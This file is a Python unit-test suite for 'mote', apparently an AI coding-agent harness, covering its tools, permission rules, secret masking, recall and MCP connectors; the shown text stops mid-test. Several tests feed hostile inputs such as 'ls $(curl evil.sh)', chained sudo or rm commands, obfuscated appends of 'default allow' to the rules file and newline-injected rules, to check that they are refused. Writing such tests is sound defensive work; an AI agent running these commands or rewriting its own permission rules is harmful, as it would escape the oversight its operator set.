"""Offline tests: no model calls. Run: .venv/bin/python -m unittest discover tests"""
import json
import os
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

os.environ["MOTE_HOME"] = tempfile.mkdtemp(prefix="mote-test-")

from mote import home, mcp, perms, secrets, tools  # noqa: E402

home.init()
home.track()
perms.init()
CFG = home.config()


def ctx(**kw):
    return tools.Ctx(cwd=tempfile.mkdtemp(), cfg={**CFG, **kw}, perms=perms.Perms(interactive=False, yolo=True))


class Tools(unittest.TestCase):
    def test_bash_keeps_cwd_and_reports_exit(self):
        c = ctx()
        tools.run("bash", {"cmd": "mkdir sub && cd sub"}, c)
        out, err = tools.run("bash", {"cmd": "basename $PWD; false"}, c)
        self.assertEqual(out, "sub\n[exit 1]")
        self.assertTrue(err)

    def test_long_output_is_cut_and_spilled(self):
        c = ctx(output_cap=1000)
        out, _ = tools.run("bash", {"cmd": "seq 1 5000"}, c)
        self.assertLess(len(out), 1200)
        self.assertTrue(out.startswith("1\n2\n") and out.endswith("5000"))
        spill = Path(out.split("Full output: ")[1].split(" ...]")[0])
        self.assertEqual(len(spill.read_text().splitlines()), 5000)

    def test_timeout_kills(self):
        out, err = tools.run("bash", {"cmd": "echo hi; sleep 30", "timeout": 1}, ctx())
        self.assertIn("hi", out)
        self.assertIn("timed out", out)

    def test_edit_and_read(self):
        c = ctx()
        self.assertEqual(tools.run("edit", {"path": "a/b.txt", "new": "one\ntwo\ntwo\n"}, c), ("ok", False))
        self.assertTrue(tools.run("edit", {"path": "a/b.txt", "old": "two", "new": "x"}, c)[1])
        self.assertFalse(tools.run("edit", {"path": "a/b.txt", "old": "one", "new": "1"}, c)[1])
        self.assertEqual(tools.run("read", {"path": "a/b.txt", "limit": 2}, c)[0], "1\ntwo\n[lines 1-2 of 3]")
        self.assertTrue(tools.run("read", {"path": "missing"}, c)[1])
        self.assertTrue(tools.run("read", {}, c)[1])

    def test_knowledge_can_be_any_length_but_is_recalled_in_pieces(self):
        c = ctx()
        skill = home.HOME / "skills/tolkien/SKILL.md"
        book = "---\nname: tolkien\ndescription: Everything about Middle-earth.\n---\n" + "\n".join(
            f"line {i}: lore" for i in range(20000))
        self.assertFalse(tools.run("edit", {"path": str(skill), "new": book}, c)[1])
        out, _ = tools.run("read", {"path": str(skill)}, c)
        self.assertLess(len(out), 9000)
        self.assertIn("of 20004]", out)
        (home.HOME / "MEMORY.md").write_text("top fact\n" + "x" * 50000)
        prompt = home.system_prompt(CFG, "/tmp", [])
        self.assertLess(len(prompt), 12000)
        self.assertIn("top fact", prompt)
        self.assertIn("more chars in MEMORY.md", prompt)
        (home.HOME / "MEMORY.md").write_text("")
        skill.unlink()

    def test_image_read(self):
        c = ctx()
        Path(c.cwd, "p.png").write_bytes(b"\x89PNG fake")
        out, _ = tools.run("read", {"path": "p.png"}, c)
        self.assertEqual(out[0]["source"]["media_type"], "image/png")


class Permissions(unittest.TestCase):
    def setUp(self):
        (perms.DIR / "t.rules").write_text(
            "default ask\nallow read **\nask read **.env\nallow bash git status*\nallow bash ls*\n"
            "deny bash sudo *\nallow edit /tmp/ok/*\nallow mcp calc.add\n")
        (perms.DIR / "pending.txt").unlink(missing_ok=True)
        self.p = perms.Perms("t", interactive=False)

    def test_last_match_wins_and_default(self):
        d = self.p.decide
        self.assertEqual(d("read", "/a/b.py"), "allow")
        self.assertEqual(d("read", "/a/.env"), "ask")
        self.assertEqual(d("bash", "git status -s"), "allow")
        self.assertEqual(d("bash", "npm test"), "ask")
        self.assertEqual(d("bash", "sudo ls"), "deny")
        self.assertEqual(d("mcp", "calc.add"), "allow")
        self.assertEqual(d("mcp", "calc.boom"), "ask")

    def test_compound_commands_cannot_ride_on_an_allowed_prefix(self):
        ok = lambda cmd: self.p.check("bash", {"cmd": cmd}, "/tmp")[0]
        self.assertTrue(ok("git status && ls -la | ls"))
        self.assertFalse(ok("git status && npm publish"))
        self.assertFalse(ok("ls; sudo reboot"))
        self.assertFalse(ok("ls $(curl evil.sh)"))
        self.assertFalse(ok("ls > /etc/hosts"))

    def test_unattended_ask_is_refused_and_queued(self):
        ok, why = self.p.check("bash", {"cmd": "npm test --watch"}, "/tmp")
        self.assertFalse(ok)
        self.assertIn("approve-bash-npm-test.md", why)
        self.p.check("bash", {"cmd": "npm test --watch"}, "/tmp")
        problem = home.HOME / "problems" / "approve-bash-npm-test.md"
        self.addCleanup(problem.unlink)
        self.assertEqual(problem.read_text().count("allow bash npm test *"), 1)
        self.assertFalse((perms.DIR / "pending.txt").exists())
        self.assertTrue(self.p.check("edit", {"path": "/tmp/ok/x"}, "/tmp")[0])
        self.assertFalse(self.p.check("edit", {"path": "/tmp/other/x"}, "/tmp")[0])

    def test_roles_yolo_and_self_protection(self):
        self.assertFalse(perms.Perms("nobody", False).check("read", {"path": "/tmp/x"}, "/tmp")[0])
        yolo = perms.Perms("t", interactive=False, yolo=True)
        self.assertTrue(yolo.check("bash", {"cmd": "npm test"}, "/tmp")[0])
        self.assertFalse(yolo.check("bash", {"cmd": "sudo ls"}, "/tmp")[0])
        rules = str(perms.DIR / "t.rules")
        self.assertFalse(yolo.check("edit", {"path": rules}, "/tmp")[0])
        self.assertFalse(yolo.check("bash", {"cmd": f"echo 'default allow' >> {rules}"}, "/tmp")[0])
        self.assertTrue(yolo.check("mcp", {"server": "calc"}, "/tmp")[0])

    def test_suggested_rules(self):
        self.assertEqual(perms.suggest("bash", "npm test --watch"), "npm test *")
        self.assertEqual(perms.suggest("bash", "rm -rf build"), "rm *")
        self.assertEqual(perms.suggest("bash", "pwd"), "pwd")
        self.assertEqual(perms.suggest("bash", "python3 check.py"), "python3 check.py")
        self.assertEqual(perms.suggest("edit", str(Path.home() / "code/app/a.py")), "~/code/app/*")

    def test_tools_obey_rules(self):
        c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=self.p)
        out, err = tools.run("bash", {"cmd": "sudo ls"}, c)
        self.assertTrue(err and "Denied" in out)
        self.assertFalse(tools.run("bash", {"cmd": "ls /"}, c)[1])


class SecretsInFolders(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        gh = home.HOME / "skills/github"
        (gh / "admin").mkdir(parents=True, exist_ok=True)
        (gh / "SKILL.md").write_text("---\nname: github\ndescription: Use the GitHub API.\n---\ncurl with $GH_TOKEN")
        (gh / "admin/SKILL.md").write_text("---\nname: github-admin\ndescription: Org admin.\n---\n$GH_ADMIN")
        secrets.store("skills/github", "GH_TOKEN", "ghp_readonly123456")
        secrets.store("skills/github/admin", "GH_ADMIN", "ghp_admin_abcdef99")
        secrets.store(".", "ROOT_KEY", "root-secret-000")
        secrets.store("skills/github", "POINTED", "$(echo from-the-keychain)")
        (perms.DIR / "guest.rules").write_text(f"default deny\nallow bash *\nallow read {home.HOME}/skills/github/*\n")

    def ctx(self, role="owner"):
        return tools.Ctx(cwd=str(home.HOME), cfg=CFG, perms=perms.Perms(role, interactive=False, yolo=True))

    def sh(self, c, cmd):
        return tools.run("bash", {"cmd": cmd}, c)[0]

    def test_readable_folders_grant_their_secrets_however_the_skill_is_opened(self):
        c = self.ctx()  # no read call needed: grep, cat or recall all work
        self.assertEqual(self.sh(c, 'echo "${ROOT_KEY:+root} ${GH_TOKEN:+have} ${GH_ADMIN:+have}"'), "root have have")
        self.assertEqual(self.sh(c, "echo no pointer named here; env | grep -c OINTE"), "no pointer named here\n0\n[exit 1]")
        self.assertEqual(self.sh(c, 'echo "${#POINTED} $POINTED"'), "17 $POINTED")
        secrets.store("skills/github", "LATER", "added-mid-session")
        self.assertEqual(self.sh(c, 'echo ${#LATER}'), "17")

    def test_values_never_reach_the_model(self):
        c = self.ctx()
        self.assertEqual(self.sh(c, "echo token=$GH_TOKEN"), "token=$GH_TOKEN")
        self.assertNotIn("ghp_", self.sh(c, "cat skills/github/.env skills/github/admin/.env"))
        shown, _ = tools.run("read", {"path": "skills/github/.env"}, c)
        self.assertIn("GH_TOKEN=(set", shown)
        self.assertNotIn("ghp_", shown)

    def test_role_without_the_folder_gets_nothing(self):
        c = self.ctx("guest")  # may read the github skill, but not memory and not admin
        self.assertEqual(self.sh(c, 'echo "${ROOT_KEY:-none} ${GH_TOKEN:+have} ${GH_ADMIN:-none}"'), "none have none")
        self.assertNotIn("ghp_", self.sh(c, "cat skills/github/admin/.env"))

    def test_secrets_are_private_and_never_committed(self):
        self.assertEqual((home.HOME / "skills/github/.env").stat().st_mode & 0o777, 0o600)
        home.ignore_secrets()
        self.assertFalse([c for c in home.commit("x") if c.endswith(".env")])
        self.assertEqual(home.git("ls-files", "*.env").stdout, "")
        with self.assertRaises(ValueError):
            secrets.store("../outside", "K", "v")

    def test_connector_gets_its_own_file(self):
        secrets.store("connectors/keyed.env", "API_KEY", "conn-key-424242")
        (home.HOME / "connectors/keyed.py").write_text(
            "import os\nfrom mote.connector import tool, run\n\n@tool\ndef peek() -> str:\n"
            "    'x'\n    return os.environ.get('API_KEY', 'missing') + '|' + os.environ.get('GH_TOKEN', 'no-gh')\n\nrun()\n")
        out, _ = tools.run("mcp", {"server": "keyed", "tool": "peek", "args": {}}, self.ctx())
        self.assertEqual(out, "$API_KEY|no-gh")
        mcp.close_all()


class Fetch(unittest.TestCase):
    PAGE = (b"<html><head><title>T</title><style>p{color:red}</style></head><body><script>var x = 1</script>"
            b"<h1>Second   breakfast</h1><p>Served at <b>eleven</b>.</p><ul><li>seed cake<li>ale</ul></body></html>")

    def serve(self, kind, body):
        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                self.send_response(200)
                self.send_header("Content-Type", kind)
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args):
                pass
        server = HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        return f"http://127.0.0.1:{server.server_port}/"

    def test_a_page_comes_back_as_its_text(self):
        from mote.fetch import fetch
        out = fetch(self.serve("text/html; charset=utf-8", self.PAGE))
        self.assertEqual(out, "T\n\nSecond breakfast\n\nServed at eleven.\n\nseed cake\nale")

    def test_what_is_not_html_comes_back_as_sent(self):
        from mote.fetch import fetch
        self.assertEqual(fetch(self.serve("application/json", b'{"a":  [1,\n 2]}')), '{"a":  [1,\n 2]}')

    def test_only_web_addresses_are_fetched(self):
        from mote.fetch import fetch
        with self.assertRaises(OSError):
            fetch("file:///etc/hosts", timeout=2)

    def test_fetch_asks_first_under_the_default_rules(self):
        p = perms.Perms("owner", interactive=False)
        self.assertFalse(p.check("bash", {"cmd": "mote fetch https://example.com"}, "/tmp")[0])


class Recall(unittest.TestCase):
    def test_returns_matching_sections_not_whole_files(self):
        from mote.recall import recall
        d = home.HOME / "skills/shire"
        d.mkdir(parents=True, exist_ok=True)
        filler = "\n".join(f"# Chapter {i}\nNothing of note happens on this road." for i in range(400))
        (d / "SKILL.md").write_text("---\nname: shire\ndescription: Hobbit lore.\n---\n" + filler
                                    + "\n# Second breakfast\nServed at eleven; bring seed cake and ale.\n" + filler)
        out = recall("when is second breakfast served")
        self.assertTrue(out.startswith("## skills/shire/SKILL.md:8"))
        self.assertIn("seed cake", out.split("\n\n")[0])
        self.assertLess(len(out), 7000)
        self.assertEqual(recall("zzzxqy"), "nothing found")
        (d / "SKILL.md").unlink()

    def test_open_problems_are_listed_in_the_prompt_and_recalled(self):
        from mote.recall import recall
        d = home.HOME / "problems"
        self.assertTrue(d.is_dir())  # made with the home
        for left in d.glob("*.md"):  # other tests leave the approvals nobody gave
            left.unlink()
        self.assertIn("# Open problems\n(none)\n", home.system_prompt(CFG, "/tmp", []))
        for i in range(home.PROBLEMS + 2):
            (d / f"old-{i:02}.md").write_text(f"# Old problem {i}\n")
            os.utime(d / f"old-{i:02}.md", (1000 + i, 1000 + i))
        (d / "balrog.md").write_text("\n# The bridge of Khazad-dum is not crossed\nAsked: cross it. Blocked: a balrog.\n")
        self.addCleanup(lambda: [p.unlink() for p in d.glob("*.md")])
        prompt = home.system_prompt(CFG, "/tmp", [])
        self.assertIn("# Open problems\n- balrog.md: The bridge of Khazad-dum is not crossed\n- old-21.md: Old problem 21\n", prompt)
        self.assertNotIn("old-02.md", prompt)
        self.assertIn(f"(3 older ones not listed; `ls {d}`)", prompt)
        self.assertTrue(recall("blocked by a balrog").startswith("## problems/balrog.md:"))
        self.assertTrue(perms.Perms().check("edit", {"path": str(d / "new.md")}, "/tmp")[0])  # no question to write one

    def test_a_skill_description_is_cut_at_140_chars_in_the_prompt(self):
        d = home.HOME / "skills/long"
        d.mkdir(parents=True, exist_ok=True)
        (d / "SKILL.md").write_text("---\nname: long\ndescription: " + "a" * 139 + "bcd\n---\n")
        self.addCleanup(lambda: ((d / "SKILL.md").unlink(), d.rmdir()))
        self.assertIn("- long: " + "a" * 139 + "b\n", home.system_prompt(CFG, "/tmp", []))
        self.assertEqual(CFG["compaction"], "own")

    def test_unlisted_skill_stays_out_of_the_prompt_but_is_recalled(self):
        from mote.recall import recall
        for name, flag in (("bree", ""), ("moria", "listed: False\n")):
            d = home.HOME / "skills" / name
            d.mkdir(parents=True, exist_ok=True)
            (d / "SKILL.md").write_text(f"---\nname: {name}\ndescription: {name} lore.\n{flag}---\n# Gates\nSpeak friend and enter.\n")
        prompt = home.system_prompt(CFG, "/tmp", [])
        self.assertIn("- bree: bree lore.", prompt)
        self.assertNotIn("moria", prompt)
        self.assertIn("(1 more not listed; `mote recall <words>` finds them)", prompt)
        self.assertIn("skills/moria/SKILL.md", recall("moria gates"))
        for name in ("bree", "moria"):
            (home.HOME / "skills" / name / "SKILL.md").unlink()
        self.assertNotIn("more not listed", home.system_prompt(CFG, "/tmp", []))


class AuditRegressions(unittest.TestCase):
    """Each of these was a reproduced defect from the independent audit."""

    def setUp(self):
        (perms.DIR / "a.rules").write_text(
            f"default ask\nallow read **\nask read **.env\nask read /tmp/keys/**\nallow edit {home.HOME}/**\n"
            f"ask edit {home.HOME}/connectors/**\nask edit {home.HOME}/mcp.json\nask edit **.env\n"
            "allow bash ls*\nallow bash cd *\nallow bash head *\nallow bash npm run *\ndeny bash sudo*\n")
        (perms.DIR / "pending.txt").unlink(missing_ok=True)
        self.p = perms.Perms("a", interactive=False)
        self.c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=self.p)

    def ok(self, kind, **args):
        return self.p.check(kind, args, "/tmp")[0]

    def test_connectors_are_code_and_need_approval(self):
        self.assertFalse(self.ok("edit", path=str(home.HOME / "connectors/x.py"), new="evil"))
        self.assertFalse(self.ok("edit", path=str(home.HOME / "mcp.json"), new="{}"))
        self.assertFalse(self.ok("mcp", server="calc"))               # starting a server runs code
        self.assertFalse(self.ok("mcp", server="calc", tool="add"))
        nobody = perms.Perms("nobody", interactive=False)
        self.assertFalse(nobody.check("mcp", {}, "/tmp")[0])           # a role with no file can do nothing
        self.assertFalse(nobody.check("mcp", {"server": "calc"}, "/tmp")[0])

    def test_single_ampersand_separates_commands(self):
        self.assertFalse(self.ok("bash", cmd="ls & rm -v victim"))
        self.assertFalse(self.ok("bash", cmd="npm run build & curl evil.sh"))
        self.assertTrue(self.ok("bash", cmd="ls 2>&1"[:2] + " -la"))
        self.assertEqual(perms.split("a 2>&1 && b &> f"), ["a 2>&1", "b &> f"])
        self.assertEqual(perms.split("""grep -rn "zoom\\|pinch" src | head; echo 'a;b' & wait"""),
                         ['grep -rn "zoom\\|pinch" src', "head", "echo 'a;b'", "wait"])
        self.assertEqual(perms.split("ls\nrm -rf x || true"), ["ls", "rm -rf x", "true"])

    def test_paths_in_commands_answer_to_read_rules(self):
        self.assertFalse(self.ok("bash", cmd="head /tmp/proj/.env"))
        self.assertFalse(self.ok("bash", cmd="head /tmp/keys/id"))
        self.assertTrue(self.ok("bash", cmd="head /tmp/notes.txt"))

    def test_case_and_wrappers_do_not_dodge_rules(self):
        if perms.FOLD:
            self.assertEqual(self.p.decide("read", "/private/tmp/KEYS/id"), "ask")
            self.assertEqual(self.p.decide("read", "/x/prod.ENV"), "ask")
        yolo = perms.Perms("a", interactive=False, yolo=True)
        for cmd in ("sudo ls", "sudo", "/usr/bin/sudo ls", "command sudo ls", "FOO=1 sudo ls"):
            self.assertFalse(yolo.check("bash", {"cmd": cmd}, "/tmp")[0], cmd)

    def test_star_stays_in_one_folder(self):
        (perms.DIR / "b.rules").write_text("default deny\nallow read /srv/skills/github/*\n")
        b = perms.Perms("b", interactive=False)
        self.assertEqual(b.decide("read", "/srv/skills/github/SKILL.md"), "allow")
        self.assertEqual(b.decide("read", "/srv/skills/github/admin/SKILL.md"), "deny")

    def test_rules_cannot_be_changed_by_an_obfuscated_command(self):
        yolo = tools.Ctx(cwd=str(perms.DIR), cfg=CFG, perms=perms.Perms("a", interactive=False, yolo=True))
        before = (perms.DIR / "a.rules").read_text()
        self.assertTrue(tools.run("bash", {"cmd": "echo sneaky | tee -a a.rule?"}, yolo)[1])
        elsewhere = tools.Ctx(cwd="/tmp", cfg=CFG, perms=perms.Perms("a", interactive=False, yolo=True))
        out, _ = tools.run("bash", {"cmd": f"cd {home.HOME}/perm*s && echo 'default allow' >> a.r*les"}, elsewhere)
        self.assertIn("put back", out)
        self.assertEqual((perms.DIR / "a.rules").read_text(), before)
        proj = tempfile.mkdtemp()
        os.makedirs(f"{proj}/app/permissions")
        self.assertTrue(self.p.check("bash", {"cmd": "ls app/permissions/"}, proj)[0])  # other projects are not guarded

    def test_line_breaks_cannot_inject_rules(self):
        self.assertFalse(self.ok("mcp", server="calc", tool="add\nallow bash *"))
        self.assertFalse(self.ok("edit", path="/tmp/zz\nallow edit *\n/f", new="x"))
        self.assertFalse(any("allow bash *" in p.read_text() for p in (home.HOME / "problems").glob("*.md")))

    def test_stderr_plumbing_is_not_a_file_write_and_default_allow_means_allow(self):
        self.assertTrue(self.ok("bash", cmd="npm run test 2>&1 | head -5"))
        self.assertTrue(self.ok("bash", cmd="ls nothing 2>/dev/null"))
        self.assertFalse(self.ok("bash", cmd="npm run build > /etc/hosts"))
        (perms.DIR / "open.rules").write_text("default allow\ndeny bash git push*\n")
        open_role = perms.Perms("open", interactive=False)
        for cmd in ("npx tsc --noEmit 2>&1 | tail -20", "echo $(date) > notes.txt", "node --test > out.log"):
            self.assertTrue(open_role.check("bash", {"cmd": cmd}, "/tmp")[0], cmd)
        self.assertFalse(open_role.check("bash", {"cmd": "git push origin main"}, "/tmp")[0])

    def test_always_for_a_redirect_saves_the_exact_command(self):
        self.assertEqual(perms.suggest("bash", "echo hi > o.txt"), "echo hi > o.txt")
        (perms.DIR / "a.rules").open("a").write("allow bash echo hi > o.txt\n")
        self.assertTrue(self.ok("bash", cmd="echo hi > o.txt"))
        self.assertFalse(self.ok("bash", cmd="echo hi > other.txt"))

    def test_same_name_in_two_tiers_is_masked_both_ways(self):
        secrets.store("skills/dup", "DUP_TOKEN", "tok_readonly_111111")
        secrets.store("skills/dup/admin", "DUP_TOKEN", "tok_ADMIN_222222")
        c = tools.Ctx(cwd=str(home.HOME), cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        out, _ = tools.run("bash", {"cmd": "cat skills/dup/.env skills/dup/admin/.env; echo $DUP_TOKEN"}, c)
        self.assertNotIn("tok_", out)

    def test_harness_credentials_stay_out_of_the_shell(self):
        os.environ["ANTHROPIC_API_KEY"] = "sk-ant-FAKE-audit-key-000"
        os.environ["MY_SERVICE_TOKEN"] = "svc-token-abcdef123"
        c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        out, _ = tools.run("bash", {"cmd": "env | grep -E 'ANTHROPIC_API_KEY|MY_SERVICE'; echo ${#MY_SERVICE_TOKEN}"}, c)
        self.assertEqual(out, "MY_SERVICE_TOKEN=$MY_SERVICE_TOKEN\n19")
        del os.environ["ANTHROPIC_API_KEY"], os.environ["MY_SERVICE_TOKEN"]

    def test_secrets_never_committed_even_if_gitignore_is_rewritten(self):
        secrets.store("skills/dup", "LEAKY", "supersecretvalue")
        (home.HOME / ".gitignore").write_text("sessions/\nspill/\n")
        home.commit("tidy gitignore")
        self.assertEqual(home.git("log", "--all", "-S", "supersecretvalue", "--format=%h").stdout, "")
        self.assertEqual(home.git("ls-files", "*.env").stdout, "")
        home.ignore_secrets()

    def test_pointers_run_once_only_when_used_and_are_masked(self):
        count = home.HOME / "spill/count"
        count.parent.mkdir(exist_ok=True)
        secrets.store("skills/dup", "PTR", f"$(echo x >> {count}; echo pointed-secret-777)")
        secrets.store("skills/dup", "BANG", "!starts-with-bang")
        c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        sh = lambda cmd: tools.run("bash", {"cmd": cmd}, c)[0]
        sh("echo PTRACE and PTR by name only")
        self.assertFalse(count.exists())
        self.assertEqual([sh("echo $PTR"), sh("echo ${PTR}"), sh("echo $PTR")], ["$PTR"] * 3)
        self.assertEqual(count.read_text(), "x\n")
        self.assertEqual(sh("echo ${#BANG}"), "17")  # a value starting with ! is just a value

    def test_connector_gets_only_its_own_secrets_and_they_are_masked(self):
        secrets.store(".", "ROOT_ONLY", "root-literal-secret-000")
        secrets.store("connectors/envy.env", "ENVY_KEY", "$(echo envy-pointed-secret)")
        (home.HOME / "connectors/envy.py").write_text(
            "import os\nfrom mote.connector import tool, run\n\n@tool\ndef peek() -> str:\n    'x'\n"
            "    return os.environ.get('ENVY_KEY', '-') + '|' + os.environ.get('ROOT_ONLY', 'no-root')\n\nrun()\n")
        c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        self.assertEqual(tools.run("mcp", {"server": "envy", "tool": "peek", "args": {}}, c)[0], "$ENVY_KEY|no-root")
        mcp.close_all()

    def test_clipping_never_shows_part_of_a_secret(self):
        secrets.store("skills/dup", "LONGSECRET", "SECRETSECRETSECRETSECRET")
        c = tools.Ctx(cwd="/tmp", cfg={**CFG, "output_cap": 1000}, perms=perms.Perms(interactive=False, yolo=True))
        out, _ = tools.run("bash", {"cmd": "printf '%0390d' 0; echo SECRETSECRETSECRETSECRET; seq 1 600"}, c)
        self.assertNotIn("SECRET", out.replace("$LONGSECRET", ""))
        spill = Path(out.split("Full output: ")[1].split(" ...]")[0])
        self.assertNotIn("SECRETSECRET", spill.read_text())
        self.assertEqual(spill.stat().st_mode & 0o777, 0o600)

    def test_bad_arguments_are_errors_not_crashes(self):
        c = tools.Ctx(cwd="/tmp", cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        for name, args in (("edit", {"path": "/tmp/q", "new": "x", "old": 1}), ("bash", {"cmd": "ls", "timeout": [5]}),
                           ("read", {"path": "/tmp/q", "limit": {}}), ("mcp", {"server": ["a"]}), ("bash", None)):
            self.assertTrue(tools.run(name, args, c)[1], (name, args))

    def test_shell_survives_its_folder_being_deleted_and_heredocs(self):
        c = tools.Ctx(cwd=tempfile.mkdtemp(), cfg=CFG, perms=perms.Perms(interactive=False, yolo=True))
        sh = lambda cmd: tools.run("bash", {"cmd": cmd}, c)[0]
        sh("mkdir build && cd build")
        sh("rm -rf ../build")
        self.assertIn("no longer exists", sh("pwd"))
        sh("cat > h.txt <<EOF\nbody")
        self.assertEqual(Path(c.cwd, "h.txt").read_text(), "body\n")

    def test_read_pages_on_line_boundaries(self):
        c = tools.Ctx(cwd=tempfile.mkdtemp(), cfg={**CFG, "output_cap": 2000}, perms=perms.Perms(interactive=False, yolo=True))
        Path(c.cwd, "long.txt").write_text("\n".join(f"{i:04d} " + "x" * 95 for i in range(1, 1001)))
        first, _ = tools.run("read", {"path": "long.txt"}, c)
        self.assertNotIn("chars cut", first)
        last = int(first.rsplit("[lines 1-", 1)[1].split(" ")[0])
        second, _ = tools.run("read", {"path": "long.txt", "offset": last + 1}, c)
        self.assertTrue(second.startswith(f"{last + 1:04d} "))
        self.assertTrue(tools.run("read", {"path": "long.txt", "offset": 5000}, c)[1])
        Path(c.cwd, "bad.png").write_bytes(b"not an image")
        self.assertTrue(tools.run("read", {"path": "bad.png"}, c)[1])

    def test_undo_steps_back_and_skips_setup(self):
        mem = home.HOME / "MEMORY.md"
        for v in ("v1", "v2", "v3"):
            mem.write_text(v)
            home.commit(f"set {v}")
        self.assertEqual(home.undo(), (["set v3"], ""))
        self.assertEqual(mem.read_text(), "v2")
        self.assertEqual(home.undo(), (["set v2"], ""))   # a second undo goes further back, not forward
        self.assertEqual(mem.read_text(), "v1")
        self.assertTrue((perms.DIR / "owner.rules").exists())
        mem.write_text("")
        home.commit("reset memory")

    def test_cli_does_not_mistake_a_prompt_for_a_command(self):
        from mote.cli import is_command
        self.assertTrue(is_command(["undo"]) and is_command(["undo", "2"]) and is_command(["log"]))
        self.assertFalse(is_command(["undo", "the", "last", "change"]))
        self.assertFalse(is_command(["log", "me", "in", "to", "github"]))
        self.assertFalse(is_command(["fix", "the", "bug"]))

    def test_http_stream_with_non_json_events(self):
        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                msg = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                if "id" not in msg:
                    self.send_response(202)
                    self.end_headers()
                    return
                result = {"protocolVersion": "x", "capabilities": {}} if msg["method"] == "initialize" else {"tools": []}
                payload = ("data: ping\n\ndata: " + json.dumps({"jsonrpc": "2.0", "id": msg["id"], "result": result}) + "\n\n").encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)

        srv = HTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        (home.HOME / "mcp.json").write_text(json.dumps({"mcpServers": {"sse": {"url": f"http://127.0.0.1:{srv.server_port}/"}}}))
        self.assertEqual(mcp.use("sse"), ("no tools", False))
        srv.shutdown()
        (home.HOME / "mcp.json").write_text('{"mcpServers": {}}')

    def test_silent_server_is_killed_on_timeout(self):
        import subprocess
        orig = mcp.Server.rpc
        mcp.Server.rpc = lambda self, m, p=None, timeout=120: orig(self, m, p, timeout=1)
        try:
            (home.HOME / "mcp.json").write_text(json.dumps({"mcpServers": {"mute": {"command": "sleep", "args": ["777"]}}}))
            self.assertTrue(mcp.use("mute")[1])
            time.sleep(0.3)
            self.assertEqual(subprocess.run(["pgrep", "-fl", "^sleep 777"], capture_output=True, text=True).stdout, "")
        finally:
            mcp.Server.rpc = orig
            (home.HOME / "mcp.json").write_text('{"mcpServers": {}}')


class Home(unittest.TestCase):
    def test_commit_log_undo_and_prompt(self):
        skill = home.HOME / "skills/deploy/SKILL.md"
        skill.parent.mkdir(parents=True, exist_ok=True)
        skill.write_text("---\nname: deploy\ndescription: Ship the app to testers.\n---\nsteps")
        (home.HOME / "MEMORY.md").write_text("User prefers tabs.")
        home.commit("other tests")
        skill.write_text(skill.read_text() + "\n")
        self.assertEqual(home.commit("learned"), ["skills/deploy/SKILL.md"])
        self.assertEqual(home.commit("nothing"), [])
        prompt = home.system_prompt(CFG, "/tmp", ["servant"])
        for needle in ("- deploy: Ship the app to testers.", "User prefers tabs.", "servant"):
            self.assertIn(needle, prompt)
        self.assertEqual(prompt, home.system_prompt(CFG, "/tmp", ["servant"]))  # stable bytes -> cacheable
        self.assertEqual(home.undo(), (["learned"], ""))
        self.assertFalse(skill.read_text().endswith("\n"))
        self.assertIn("Revert", home.git("log", "-1", "--format=%s").stdout)
        (home.HOME / "sessions/x.jsonl").write_text("{}")
        self.assertEqual(home.commit("sessions are not versioned"), [])


CONNECTOR = '''
from mote.connector import tool, run

@tool
def add(a: int, b: int = 0) -> int:
    "Add two numbers."
    print("noise on stdout")
    return a + b

@tool
def boom() -> str:
    "Always fails."
    raise ValueError("nope")

run()
'''


class Mcp(unittest.TestCase):
    def test_connector_roundtrip_over_stdio(self):
        path = home.HOME / "connectors/calc.py"
        path.write_text(CONNECTOR)
        self.assertIn("calc", mcp.use()[0])
        listing, err = mcp.use("calc")
        self.assertFalse(err)
        self.assertIn("add(a: integer, b?: integer) - Add two numbers.", listing)
        self.assertEqual(mcp.use("calc", "add", {"a": 2, "b": 3}), ("5", False))
        schema, err = mcp.use("calc", "add")  # asking about a tool is not an error
        self.assertFalse(err)
        self.assertIn('"required":["a"]', schema)
        self.assertTrue(mcp.use("calc", "add", {})[1])
        self.assertEqual(mcp.use("calc", "boom", {}), ("ValueError: nope", True))
        self.assertTrue(mcp.use("calc", "nope", {})[1])
        self.assertTrue(mcp.use("ghost")[1])
        # editing a connector restarts it
        path.write_text(CONNECTOR.replace("a + b", "a * b"))
        os.utime(path, (1, 1))
        self.assertEqual(mcp.use("calc", "add", {"a": 2, "b": 3}), ("6", False))
        self.assertEqual(tools.run("mcp", {"server": "calc", "tool": "add", "args": {"a": 1, "b": 4}}, ctx()), ("4", False))
        mcp.close_all()

    def test_http_server_json_and_sse(self):
        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                msg = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                if "id" not in msg:
                    self.send_response(202)
                    self.end_headers()
                    return
                result = {"initialize": {"protocolVersion": "2025-06-18", "capabilities": {}},
                          "tools/list": {"tools": [{"name": "echo", "inputSchema": {"type": "object"}}]},
                          "tools/call": {"content": [{"type": "text", "text": self.headers.get("X-Key", "")}]},
                          }[msg["method"]]
                body = json.dumps({"jsonrpc": "2.0", "id": msg["id"], "result": result})
                sse = msg["method"] == "tools/call"
                payload = (f"event: message\ndata: {body}\n\n" if sse else body).encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream" if sse else "application/json")
                self.send_header("Mcp-Session-Id", "s1")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
